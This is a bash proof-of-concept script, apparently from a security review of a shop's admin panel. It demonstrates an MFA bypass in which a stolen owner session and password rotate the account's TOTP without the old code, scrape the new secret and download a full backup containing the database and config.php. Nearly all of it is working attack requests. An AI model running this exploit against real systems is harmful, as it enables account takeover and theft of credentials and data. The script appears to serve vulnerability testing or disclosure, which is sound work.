#!/bin/bash
# R74 sec: a stolen MFA owner session + its password (no TOTP) rotates its own TOTP in Admin -> My account (password only),
# reads the new secret on the next page, and then has the "second factor" every backup action asks for: downloads a full
# backup (live DB with every admin's TOTP secret + config.php).
. "$(dirname "$0")/lib.sh"
J=$W/out/stolen.jar
# 0. the victim's session (signed in with password + TOTP); the attacker holds this cookie and knows the password only
login $J r74owner R74-owner-password "$(php $W/scripts/totp.php $W/shop $W/out/r74owner.totp)"
# make a fresh backup (password only, allowed) so there is something to download
T=$(csrf $J); curl -s -b $J -c $J -o /dev/null -w "create backup %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode current_password=R74-owner-password "$B?p=backups&action=create"
P1=$(rows $J | head -1 | cut -d'|' -f1); echo "backup: $P1"
# 1. download without a code: refused
T=$(csrf $J); curl -s -b $J -c $J -o $W/out/dl0.bin -w "download w/o TOTP: %{http_code} %{content_type}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$P1" --data-urlencode current_password=R74-owner-password "$B?p=backups&action=download"
# 2. My account -> new TOTP with the password only
T=$(csrf $J my_account); curl -s -b $J -c $J -o /dev/null -w "my_account mfa rotate %{http_code} %{redirect_url}\n" --data-urlencode "csrf_token=$T" --data-urlencode current_password=R74-owner-password "$B?p=my_account&action=mfa"
SECRET=$(curl -s -b $J -c $J "$B?p=my_account" | tr -d '\n' | grep -o 'data-my-account-enrollment>.*' | grep -o '<code>[A-Z2-7]\{16,\}</code>' | head -1 | sed 's/<[^>]*>//g')
echo "new secret shown to the attacker: $SECRET"
echo "$SECRET" > $W/out/attacker.totp
CODE=$(php $W/scripts/totp.php $W/shop $W/out/attacker.totp)
# 3. download the full backup with the attacker's own code
T=$(csrf $J); curl -s -b $J -c $J -o $W/out/stolen.tar -w "download with attacker's code: %{http_code} %{content_type} %{size_download} bytes\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$P1" --data-urlencode current_password=R74-owner-password --data-urlencode "current_mfa=$CODE" "$B?p=backups&action=download"
tar tf $W/out/stolen.tar 2>/dev/null | head
